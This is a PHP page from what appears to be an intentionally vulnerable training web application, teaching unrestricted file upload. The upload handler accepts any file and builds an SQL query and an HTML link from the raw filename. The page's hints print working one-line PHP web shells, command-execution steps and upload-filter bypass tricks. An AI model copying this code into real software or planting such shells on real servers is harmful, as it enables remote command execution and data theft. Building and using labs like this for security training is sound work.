<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'File Upload Unrestricted';
include '../includes/header.php';
$msg=''; $uploaded_path='';
$upload_dir='../uploads/';
if(!is_dir($upload_dir)) mkdir($upload_dir,0777,true);

if($_SERVER['REQUEST_METHOD']==='POST' && isset($_FILES['file'])){
    $file=$_FILES['file'];
    $filename=$file['name'];
    $dest=$upload_dir.$filename;
    if(move_uploaded_file($file['tmp_name'],$dest)){
        $url="/vulnapp/uploads/$filename";
        $msg="✅ File uploaded: <a href='$url' target='_blank'>$url</a>";
        siem_log($conn,'CRITICAL','FILE_UPLOAD',"Malicious file uploaded: $filename",$filename);
        mysqli_query($conn,"INSERT INTO uploads (user_id,filename,original_name) VALUES ({$_SESSION['user_id']},'$filename','$filename')");
    } else {
        $msg="❌ Upload failed!";
    }
}
?>
<div class="container">
<div class="page-title">📤 Unrestricted File Upload</div>
<div class="page-desc">ID: fu-01 | CRITICAL — No file type restriction! Upload PHP shells!</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">📤 Upload Any File</div>
  <?php if($msg): ?><div class="alert alert-warn">⚠️ <?php echo $msg; ?></div><?php endif; ?>
  <form method="POST" enctype="multipart/form-data">
    <div class="form-group"><label>Select File (try uploading shell.php!)</label><input type="file" name="file" style="padding:4px;"></div>
    <button type="submit" class="btn btn-danger">📤 Upload</button>
  </form>
  <div class="hint-box hint-tip" style="margin-top:10px;"><div class="hint-title">💡 Quick PHP Shell</div>
  Create file <code>shell.php</code> with content:<br>
  <code>&lt;?php system($_GET['cmd']); ?&gt;</code><br>
  Upload → Access: <code>/vulnapp/uploads/shell.php?cmd=whoami</code>
  </div>
</div>
<div class="card">
  <div class="card-title">💡 Attack Steps</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ PHP Web Shell Upload</div>
  1. Create <code>shell.php</code>:<br>
  <code>&lt;?php echo shell_exec($_GET['cmd']); ?&gt;</code><br>
  2. Upload via form<br>
  3. Access: <code>/vulnapp/uploads/shell.php?cmd=whoami</code><br>
  4. RCE: <code>?cmd=dir</code> or <code>?cmd=id</code>
  </div>
  <div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">🔧 Burp Upload Bypass</div>
  Change Content-Type to image/jpeg in Burp<br>
  Try double extension: <code>shell.php.jpg</code><br>
  Try null byte: <code>shell.php%00.jpg</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
